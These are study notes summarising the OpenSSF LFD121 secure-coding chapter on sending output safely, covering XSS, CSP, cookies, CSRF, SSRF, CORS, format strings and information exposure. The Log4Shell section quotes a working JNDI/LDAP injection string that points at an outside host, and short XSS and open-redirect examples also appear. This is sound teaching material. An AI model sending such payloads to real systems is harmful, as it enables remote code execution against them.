# LFD121 – Chapter 10. Sending Output
*Sending output securely* · Part 2 – Implementation · Lesson: **Sending Output Securely**

> Source: [OpenSSF – LFD121, "Sending Output" section](https://github.com/ossf/secure-sw-dev-fundamentals/blob/main/docs/lfd121.md#sending-output) (CC-BY 4.0). My own summary.
> Labs: [xss](https://best.openssf.org/labs/xss.html) · [csp1](https://best.openssf.org/labs/csp1.html) · [format-strings](https://best.openssf.org/labs/format-strings.html)

## Objectives
1. Send output securely.
2. Counter **Cross-Site Scripting (XSS)**.
3. Use **HTTP hardening headers**, especially **CSP**.
4. Prevent other output-related web vulnerabilities: cookies, CSRF, open redirects, SSRF, CORS.
5. Use **format strings and templates** securely.
6. Reduce **information exposure**, caching of sensitive data and **side channels**.

## In short
- **Minimize the information** shown to untrusted users: no version number before login; generic "login failed"; hidden passwords; no comments in code sent to clients. Details go in **logs**.
- **Declare MIME type and charset** (UTF-8): don't let the browser guess.
- **GET and HEAD must not have permanent effects.** Use POST, PUT, DELETE for changes.
- **XSS** (CWE-79, #2 in the CWE Top 25): **auto-escaping frameworks** (React JSX, Rails ERB, Jinja). HTML-escape `& < > " '`. For allowed HTML, an allowlist library.
- **CSP** = defense in depth: `default-src 'self'` (no inline, no eval); `frame-ancestors 'none'` against clickjacking.
- **Other headers**: `X-Content-Type-Options: nosniff`, `X-Frame-Options`, **HSTS**. Beware **newlines in headers** (header splitting).
- **Session cookies**:
  - **Secure, HttpOnly, SameSite=Lax/Strict** flags;
  - ID of at least **128 bits** generated with a **CSPRNG**;
  - **new ID on every login** (against session fixation);
  - a logout that **really works**.
- **CSRF**: the framework's anti-CSRF token + SameSite. It has become rare thanks to **secure defaults**.
- **Open redirect** (CWE-601): server-side ID → URL mapping, or an allowlist.
- **Named `target`** to other sites → `rel="noopener"`.
- **SSRF** (OWASP #10): restrict URLs built from untrusted data (https only, no ports or userinfo).
- **CORS**: relaxes the same-origin policy. Careful with `Allow-Credentials`; `Vary: Origin`.
- **Format strings and templates**: **untrusted users must not control the format** (C `printf %n`, **Log4Shell**).
- **No caching of sensitive data** (`Cache-Control: no-store`). **Side channels**: timing, cache, power consumption, data remanence.

---

## 1. Introduction to output
Everything that applies to calling other programs (sanitize, escape, normalize) applies to output too.

### Minimizing information
- **Before authentication, as little as possible**, and no **version number**: those who don't update would announce to attackers that they're vulnerable.
- **Failed login**: say it failed, **not why**. Never "password *almost* correct".
- **Passwords not visible** (`type="password"`), against shoulder surfing and video recordings.
- **Sensitive data** on a separate page or behind a show/hide button, **hidden by default**.
- **Few comments** in code sent to the client (JS minification helps).

### Output and DoS
An attacker can **refuse or read output extremely slowly** and block the program.
- **Release locks** before replying.
- **Timeouts** on network writes.
- Measure elapsed time and abort if it's suspiciously slow.
- Asynchronous I/O is less vulnerable, but not immune.

### HTTP conventions
- **GET and HEAD** are only for reading, **without permanent effects**: a GET fires on a simple link click. To buy, sell or delete use **POST, PUT, DELETE**.

### Tell the recipient how to interpret the output
- Explicit **MIME type**.
- Explicit **charset**, usually **UTF-8**: preferably in the HTTP header (`charset`), otherwise `<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">`.
- Otherwise the attacker can lead the browser to **guess wrong**.
- More generally: **escape output** the attacker can influence.

---

## 2. Cross-Site Scripting (XSS) 
- **What it is**: the attacker inserts data into a valid page that the browser interprets as **code** (e.g. `<script>do_something_malicious();</script>`). Abbreviated XSS because "CSS" already means style sheets.
- The browser **assumes** everything it receives was intended by the sender.
- **Who is attacked**: the **browser** (the user). **Where the bug is**: in the **sender's code** (the server).
- **Three variants**:
  | Type | Mechanism |
  |---|---|
  | **Persistent (stored)** | the payload is saved in the DB (e.g. a comment) and served to other users |
  | **Reflected** | the payload is in the request (usually the URL) and immediately **sent back** |
  | **DOM-based** | the client sends the payload to itself via the DOM and JavaScript |
- **CWE-79**, CWE Top 25 **#2** (2019 and 2021) · part of OWASP 2021 **#3 Injection**.

### Solution: escaping output
- **Standard HTML escaping**:
  | Original | Escaped |
  |---|---|
  | `&` | `&amp;` |
  | `<` | `&lt;` |
  | `>` | `&gt;` |
  | `"` | `&quot;` |
  | `'` | `&#39;` or `&apos;` |
  - These apply **only to HTML**: URLs and HTTP headers have their own rules.
- **Escaping by hand requires perfection**: at 99.9% correctness over 1,000 output points, you're **vulnerable**.
- **Best solution: a framework or library with auto-escaping.** The template is trusted and passes as-is; data is escaped by default.
  - **React** (JSX), **Ruby on Rails** (ERB), **Flask/Jinja**, and many others.
  - Choose **only** frameworks that HTML-escape **by default**.
- **If you must let some HTML through** (e.g. `<i>`): the logic gets complex (paired tags, nesting, attributes). Developers often let **too much** through. Use libraries **already designed** to allow only an allowlist.
- **URLs inside HTML**: have different escaping rules. Format `scheme:[//authority]path[?query][#fragment]`: encode in UTF-8, then `%hh` for all bytes except safe ones (`A-Z a-z 0-9 . - * _`). (Java's `URLEncoder` turns space into `+`, others into `%20`.)
- **Alternatives and supports**:
  - a **wrapper** that escapes **and** outputs together. No: `SendOutput(EscapeHTML(data))` → sooner or later someone writes `SendOutput(data)`;
  - **strict input filtering** (no `& < > " '`): useful as hardening, **but not enough** (O'Malley needs the apostrophe);
  - **`HttpOnly` cookies**: light hardening, scripts can't read the cookie;
  - **CSP**: limits the damage when a mistake is made.

---

## 3. Content Security Policy (CSP)
- **What it is**: tells the browser what's allowed. It doesn't prevent most attacks, but makes many vulnerabilities **harder to exploit** and **reduces their impact** (**defense in depth**).
- **How it's sent**:
  - the `Content-Security-Policy` HTTP header;
  - alternatively `<meta http-equiv="Content-Security-Policy">`, as early as possible in the page (worse, since parsing has already started).
- **Key function**: controlling **which scripts may run**. It separates code and data and applies least privilege.
```
Content-Security-Policy: default-src 'self';
```
  - Resources (scripts, styles) **only from your own site**; **no inline scripts or styles and no `eval`**.
  - Requires moving JS and CSS into **separate files**. Good practice anyway, and an XSS can no longer inject scripts easily.
- **Relax the policy judiciously** (least privilege):
  1. a restrictive policy on as many pages as possible, relaxed only where needed;
  2. allow **specific external sites** (privacy caveat: they see IPs and accesses);
  3. allow **specific hashes** of inline scripts (`'sha256-…'`), as an intermediate step.
- **`frame-ancestors`** against **clickjacking** (the user's click "hijacked" through frames): `'none'` if you don't use frames, `'self'` if you do.

## 4. Other HTTP hardening headers
| Header | Value | Purpose |
|---|---|---|
| **X-Content-Type-Options** | `nosniff` | the browser must not guess the MIME type |
| **X-Frame-Options** | `DENY` / `SAMEORIGIN` | anti-clickjacking (superseded by `frame-ancestors`, but needed for Internet Explorer) |
| **Strict-Transport-Security (HSTS)** | `max-age=31536000` | **HTTPS only** for the next N seconds (here one year) |
- To check them: **securityheaders.com**.
- **HTTP header splitting**: if attacker data ends up in a header with a **newline**, the rest becomes an attacker-controlled header (HTTP/1.1 and 2). **Validate.**

---

## 5. Cookies and login sessions
### Cookie attributes
- **Expiration**: no expiration = **session cookie** (disappears when the browser closes); with expiration = **permanent cookie**.
- **`Secure`**: sent **only over HTTPS**.
- **`HttpOnly`**: **invisible to JavaScript**.
- **`SameSite`**:
  - `None`: always sent;
  - `Lax`: sent from other sites only for navigation **GETs** (the **modern default**);
  - `Strict`: only from your own site.
  - Set **at least `Lax`**.
- **Tracking cookies** (`SameSite=None`, long expiration) are a privacy problem, regulated by consent laws.

### Sessions (session id in a cookie)
1. **Unpredictable session id**:
   - at least **128 random bits**;
   - generated with a **CSPRNG** (No: `random()` or "last id + 1");
   - transmitted **encrypted**: `Secure` flag and always HTTPS.
2. **Secure attributes**: `HttpOnly`; prefer session cookies, or permanent cookies of **a few days** at most.
3. **Correct login and logout**:
   - **New session id on every login**, never reusing the existing one. Otherwise → **session fixation**. **CWE-384**.
   - **A logout that really works**: invalidate the session **on the server** (remove the record) and delete the cookie in the browser.
   - **Automatic logout** of idle sessions.
- Usually the framework handles this: **verify** that it does it well.

## 6. CSRF / XSRF 
- **What it is**: the attacker gets the user's browser (already logged in, e.g. to a bank) to send a request to the server, which executes it as if the user intended it.
- > **XSS fools the client** (exploits the user's trust in the server) · **CSRF fools the server** (exploits the server's trust in the client).
- **Countermeasures**:
  1. A secret per-user **CSRF token** in every form and URL with side effects, verified by the server. Built into almost all frameworks: don't disable it.
  2. **`SameSite=Lax/Strict` cookies**: a request originating from another site doesn't carry the session cookie.
  3. **Additional traditional protections**: logout on inactivity; **re-authentication** for dangerous actions (deleting the account, transfers).
- **Lesson**: CSRF has become rare thanks to the **secure defaults** of frameworks and browsers. Entire **classes** of vulnerabilities can be eliminated.
- **CWE-352**. Dropped from the OWASP Top 10 2017 precisely thanks to frameworks.

## 7. Open redirects and forwards 
- **Open redirect**: e.g. `https://bank.example.com/redirect?url=https://attacker.example.net`. The user sees a trusted domain and lands on the attacker's: **more convincing phishing**.
- **Forward**: the app forwards the request to another part of itself, which mistakes it for **internal** and grants undue privileges.
- **Countermeasures (OWASP)**:
  1. avoid redirects and forwards;
  2. don't use a user-supplied URL as the destination;
  3. the user provides an **ID or token**, mapped **server-side** to the URL (beware ID enumeration);
  4. if input is needed, verify it's valid and **authorized**;
  5. **allowlist** of trusted URLs or hosts.
- The problem isn't the redirect, it's the **unvalidated** redirect.
- **CWE-601**.

## 8. HTML `target` and `window.open()`
- `target="_blank"` **is no longer a problem**: modern browsers add `noopener`.
- **There's still a risk if all three conditions hold**:
  1. you use `<a target="name">` or `window.open()` with a **named target**;
  2. the loaded page comes from a **not fully trusted** site;
  3. the name is **not** `_self`, `_blank`, `_parent` or `_top`.
- **The problem**: the new page gets `window.opener` and can **manipulate the originating tab**, e.g. `window.opener.location.href = newURL` (**tabnabbing**).
- Avoid named targets to external sites, or add **`rel="noopener"`**.
- `noreferrer` is only needed if you loosened the default referrer policy (`strict-origin-when-cross-origin`). You can write `rel="noopener noreferrer"`.

## 9. SSRF (Server-Side Request Forgery) 
- **URI** (RFC 3986): `scheme:[//authority]path[?query][#fragment]`, with authority `[userinfo@]host[:port]`.
- **What an attacker URL can do**:
  - use unexpected **schemes**: `file:`, `gopher:` (protocol confusion);
  - point to an unexpected **host**, even **the server itself** or the internal network;
  - specify **userinfo** and **any port**;
  - encode characters to evade checks.
- **SSRF** = the server is tricked into making requests to poorly controlled URLs.
- **Don't build URLs from untrusted data.** If you must: **restrict** the possible URLs as much as you can (only `https:`, no ports or userinfo, allowlisted hosts).
- **OWASP 2021 #10** · **CWE-918**.

## 10. Same-Origin Policy and CORS
- **Same-origin policy**: JavaScript in the browser can interact **only with the same origin**.
  - **Origin = scheme + host + port**: `https://example.com/foo` and `/bar` share an origin (https, 443, example.com).
  - Without this rule, a malicious script could send private data anywhere or attack other sites.
- **CORS** (*Cross-Origin Resource Sharing*): the server declares **which origins** may access **which resources** with **which methods**. Used with cross-origin `XMLHttpRequest` and `fetch`.
- **Simple request**: a single interaction. Applies if:
  - the method is GET, HEAD or POST;
  - there are only automatic or *safelisted* headers;
  - the `Content-Type` is `x-www-form-urlencoded`, `multipart/form-data` or `text/plain`.
  - The browser sends `Origin`, the server replies with `Access-Control-Allow-Origin` (`*` = everyone).
- **Preflighted request**: first an `OPTIONS` ("is it safe to send?"), then the real request. More latency: prefer simple requests when you can.
- **Credentials** (cookies): not sent by default. With the relevant flag the server must reply `Access-Control-Allow-Credentials: true`.
  - **Very risky**: better **not to use it**, or only with **very strict** origins.
- **Public, invariant data** → `Access-Control-Allow-Origin: *` is fine.
- **Responses that vary by origin** → add **`Vary: Origin`** so data doesn't leak between origins (via the cache).

## 11. Format strings and templates
- Formatting and template systems: powerful, and useful **against** XSS with auto-escaping.
- **Don't let untrusted users control the format or template**: some systems **execute code** or reveal data; even the others can produce misleading or huge output.
- **C is especially dangerous**: `printf()`, `fprintf()`, `snprintf()`, `syslog()`, `setproctitle()` assume the format is trusted. With an attacker-controlled format:
  - very long output → buffer overflow;
  - **arbitrary memory reads**;
  - **`%n`** → **arbitrary memory writes**.
  - Check functions starting with `err` or `warn`, containing `log` or ending in `printf`.
- **Untrusted users must not supply the format.** If needed: only allowed (validated) formats, or libraries designed for untrusted templates. Make sure output only reaches the same user.
- **i18n / l10n** (`gettext()`): it's fine for the (user-supplied) **locale** to **choose** among formats that are all trusted.

> **Real case – Log4Shell (CVE-2021-44228)**
> - **log4j 2.x** (Java), used everywhere: iPhone, Tesla, Minecraft chat.
> - With *lookup substitution* enabled, a log message like `${jndi:ldap://45.83.193.150:1389/Exploit}` caused **code to be loaded and executed from an LDAP server**.
> - The project had **almost 8,000 tests**, but they all checked that *intended* features worked; **none** checked that *unwanted* ones didn't.
> - **Lesson**: untrusted users must not control the output format, and you need **negative tests**.

## 12. Minimizing feedback (information exposure) 
- A privileged request **succeeds or fails**; say as little as possible about why it failed. **Details go in the audit logs.**
- **Examples**:
  - no **version** before authentication;
  - **password hidden** while typing (at most the last character). An "eye" icon is fine, because it's the user's explicit choice;
  - failed login → "**wrong username or password**", without saying which;
  - **registration or password reset**: don't reveal whether the email **already exists** or **doesn't exist** (prevents account enumeration);
  - no sensitive data shown unless needed right then;
  - **no stack traces** to untrusted users.
- **Implement audit logs early**: they also help debugging and remove the temptation to show users too much.
- Clear permissions and namespaces, so nobody receives data they shouldn't.
- **CWE-200** *Exposure of Sensitive Information to an Unauthorized Actor*.

## 13. Don't cache sensitive data
- Serve highly sensitive data from **a few dedicated pages** and **disable caching** on the server (memcached, Redis), client and proxies.
```
Cache-Control: no-cache, no-store, must-revalidate
Pragma: no-cache
Expires: 0
```
  - For modern browsers only, this is enough: `Cache-Control: no-store, must-revalidate`.
- In 2017, **70%** of tested financial, healthcare, insurance and utility sites used only **non-standard** (Internet Explorer) mechanisms and did **not** prevent caching. **Use standard interfaces** for security functions.

> **Real case – ChatGPT (2023)**
> 1. A bug in the **Redis** library (cancelled requests corrupting the connection) showed **other users** the name, email, payment address, last 4 digits and expiration of the card.
> 2. A different issue: a crafted link caused **an access token to be cached on the CDN**, allowing **account takeover**.

## 14. Side-channel attacks
- **What they are**: obtaining information by exploiting **how** the software is implemented, not a flaw in the algorithm.
  - **Timing**: measuring times, even over the network with statistics.
  - **Cache**: monitoring the cache on shared hardware (cloud).
  - **Power monitoring**: power consumption.
  - **Data remanence**: data read after a presumed deletion.
- **Typical target: cryptography**. Crypto libraries must be designed against these attacks.
- **Countermeasures**: eliminate **sharing** (dedicated hardware, **single-tenant**), make power consumption hard to measure.
- Today they're **less common**: first eliminate XSS, buffer overflows and the like. Attackers don't bother if easier vulnerabilities exist.

---

## Course quizzes (from the text)

Try to answer before opening the solution.

<details><summary><b>4.1</b> No need to tell the browser the type and encoding, it guesses anyway?</summary>
<b>False</b> — <i>Why:</i> attackers craft data specifically to fool the heuristics</details>

<details><summary><b>4.2</b> Is an auto-escaping framework among the best defenses against XSS?</summary>
<b>True</b> — <i>Why:</i> escaping every fragment by hand is impractical</details>

<details><summary><b>4.3</b> Does a CSP with no inline and JS only from trusted locations reduce XSS impact?</summary>
<b>True</b></details>

<details><summary><b>4.4</b> Do headers like HSTS help hardening?</summary>
<b>True</b></details>

<details><summary><b>4.5</b> Reuse the session id when the user logs in again?</summary>
<b>False</b> — <i>Why:</i> a new session must be created (session fixation)</details>

<details><summary><b>4.6</b> Is CSRF less common thanks to framework and browser countermeasures?</summary>
<b>True</b> — <i>Why:</i> secure defaults eliminate whole classes of vulnerabilities</details>

<details><summary><b>4.7</b> Is a redirector fine if the URL is sanitized to allow only trusted URLs?</summary>
<b>True</b> — <i>Why:</i> the problem is the <b>unvalidated</b> redirect</details>

<details><summary><b>4.8</b> Links to other sites with <code>target="new_window"</code> → need <code>rel="noopener"</code>?</summary>
<b>True</b></details>

<details><summary><b>4.9</b> URLs are just addresses, no need to validate them?</summary>
<b>False</b> — <i>Why:</i> SSRF risk</details>

<details><summary><b>4.10</b> True statements about formats — (a) don't let untrusted users control the format · (b) C assumes the format is trusted · (c) "formatting systems are rare"</summary>
<b>(a) True, (b) True, (c) False</b></details>

<details><summary><b>4.11</b> Show a stack trace to an untrusted network user?</summary>
<b>False</b> — <i>Why:</i> details go in the logs</details>

---

## Key takeaways
1. **Show the minimum** (no version, generic "login failed", no stack traces); details go in the **logs**. (CWE-200)
2. **Explicit MIME and charset**; **GET without permanent effects**; timeouts and locks released early.
3. **XSS** (CWE-79, #2): **auto-escaping frameworks**; escape `& < > " '`; allowed HTML only through an allowlist library; URLs have their own escaping.
4. **CSP `default-src 'self'`** (no inline, no eval) + **`frame-ancestors 'none'`**. Headers: **nosniff**, X-Frame-Options, **HSTS**. Beware newlines in headers.
5. **Cookies**: `Secure`, `HttpOnly`, `SameSite=Lax/Strict`. **Session id ≥128 bits from a CSPRNG**, **new on every login** (CWE-384), real server-side logout.
6. **CSRF** (fools the server) vs **XSS** (fools the client): token + SameSite.
7. **Open redirect** → server-side ID mapping or allowlist (CWE-601). **Named `target`** → `rel="noopener"`.
8. **SSRF** (OWASP #10): https only, no ports or userinfo, allowlisted hosts.
9. **CORS**: avoid `Allow-Credentials`; `*` only for public data; `Vary: Origin`.
10. **Format strings**: never user-controlled (`printf %n`); **Log4Shell** → negative tests are needed.
11. **No caching** of sensitive data (`Cache-Control: no-store`, standard). **Side channels**: timing, cache, power, remanence.

## Review questions
<details><summary>What are the three kinds of XSS?</summary>
Persistent or stored (saved in the DB and served to others), reflected (immediately sent back from the request, often the URL), DOM-based (the client injects the payload into itself via the DOM and JS).</details>

<details><summary>Why isn't escaping output by hand enough, and what do you do instead?</summary>
You'd have to be perfect at every output point, even after every change. Use a framework or template engine that auto-escapes by default, plus CSP as defense in depth.</details>

<details><summary>What does Content-Security-Policy: default-src 'self' do?</summary>
It allows loading resources (scripts, styles…) only from the same origin and forbids inline scripts and styles and eval. So an XSS can't easily execute injected code.</details>

<details><summary>What are the requirements for a session id, and what happens at login?</summary>
At least 128 bits from a CSPRNG, sent only over HTTPS (Secure flag), HttpOnly and SameSite cookie. A new id must be generated on every login (against session fixation), and logout must invalidate it server-side.</details>

<details><summary>What's the difference between XSS and CSRF?</summary>
XSS fools the client: the browser runs malicious code that came from a trusted site. CSRF fools the server: it executes a request that the logged-in user's browser sent at another site's instigation.</details>

<details><summary>Why is Log4Shell an example of format string/template injection?</summary>
User data that ended up in logs was interpreted as expressions (${jndi:ldap://…}) and caused remote code to be loaded and executed. The user effectively controlled the output format, and no test checked that the unwanted feature didn't work.</details>

<details><summary>Why not show the version number before login?</summary>
Anyone who hasn't updated would be announcing to attackers that they're vulnerable. Before authentication, show as little as possible; details go in the logs.</details>

<details><summary>Why mustn't GET and HEAD have permanent effects?</summary>
Because browsers, proxies and crawlers can repeat, prefetch or cache them, and a link or image on another site can trigger them (opening the door to CSRF). Use POST, PUT or DELETE for changes.</details>

<details><summary>Code (template): <code>&lt;div&gt;Hello {{ name | safe }}&lt;/div&gt;</code>. What's the risk?</summary>
<code>safe</code> turns off auto-escaping: if <code>name</code> contains <code>&lt;script&gt;</code>, it runs. That's XSS (CWE-79). Keep auto-escaping on and, if you need HTML, filter it with an allowlist library.</details>

<details><summary>Which flags should a session cookie have, and what does each do?</summary>
<b>Secure</b>: sent only over HTTPS. <b>HttpOnly</b>: not readable by JavaScript (limits theft via XSS). <b>SameSite=Lax/Strict</b>: not sent on cross-site requests (against CSRF).</details>

<details><summary>Code: <code>/logout?next=https://...</code> redirects to the received URL. What's the vulnerability and how do you fix it?</summary>
<b>Open redirect</b> (CWE-601): an attacker uses your domain to send victims to a phishing site. Use a server-side ID mapped to fixed URLs, or an allowlist of destinations.</details>

<details><summary>A service fetches a preview of a user-supplied URL. Which attack must you consider and how do you limit it?</summary>
<b>SSRF</b> (OWASP #10): the attacker makes the server contact internal addresses (e.g. the cloud metadata service). Restrict URLs: https only, allowlisted hosts, no ports or userinfo, and block internal addresses.</details>

<details><summary>Why is <code>Access-Control-Allow-Origin</code> reflecting any origin together with <code>Allow-Credentials: true</code> dangerous?</summary>
Any site can make authenticated requests with the user's cookies and read the responses, bypassing the same-origin policy. Use <code>*</code> only for public data, without credentials; add <code>Vary: Origin</code>.</details>

<details><summary>C code: <code>printf(user_input);</code>. What's wrong?</summary>
The user controls the format string: <code>%x</code> reads the stack, <code>%n</code> writes to memory. Write <code>printf("%s", user_input);</code>.</details>

<details><summary>How do you keep sensitive data out of caches, and which side channels exist?</summary>
The <code>Cache-Control: no-store</code> header. Side channels: response time (timing), CPU caches, power consumption, data left in memory or on disk (data remanence).</details>

## Links
- Separating data and control (CSP), hardening → [04](04-secure-design-principles.md)
- HTML input validation, authn → [07](07-input-validation.md)
- Injection, logging → [09](09-calling-other-programs.md)
- Web application scanners → [12](12-verification.md) · CSPRNG, TLS, cryptographic side channels → [14](14-cryptography.md)
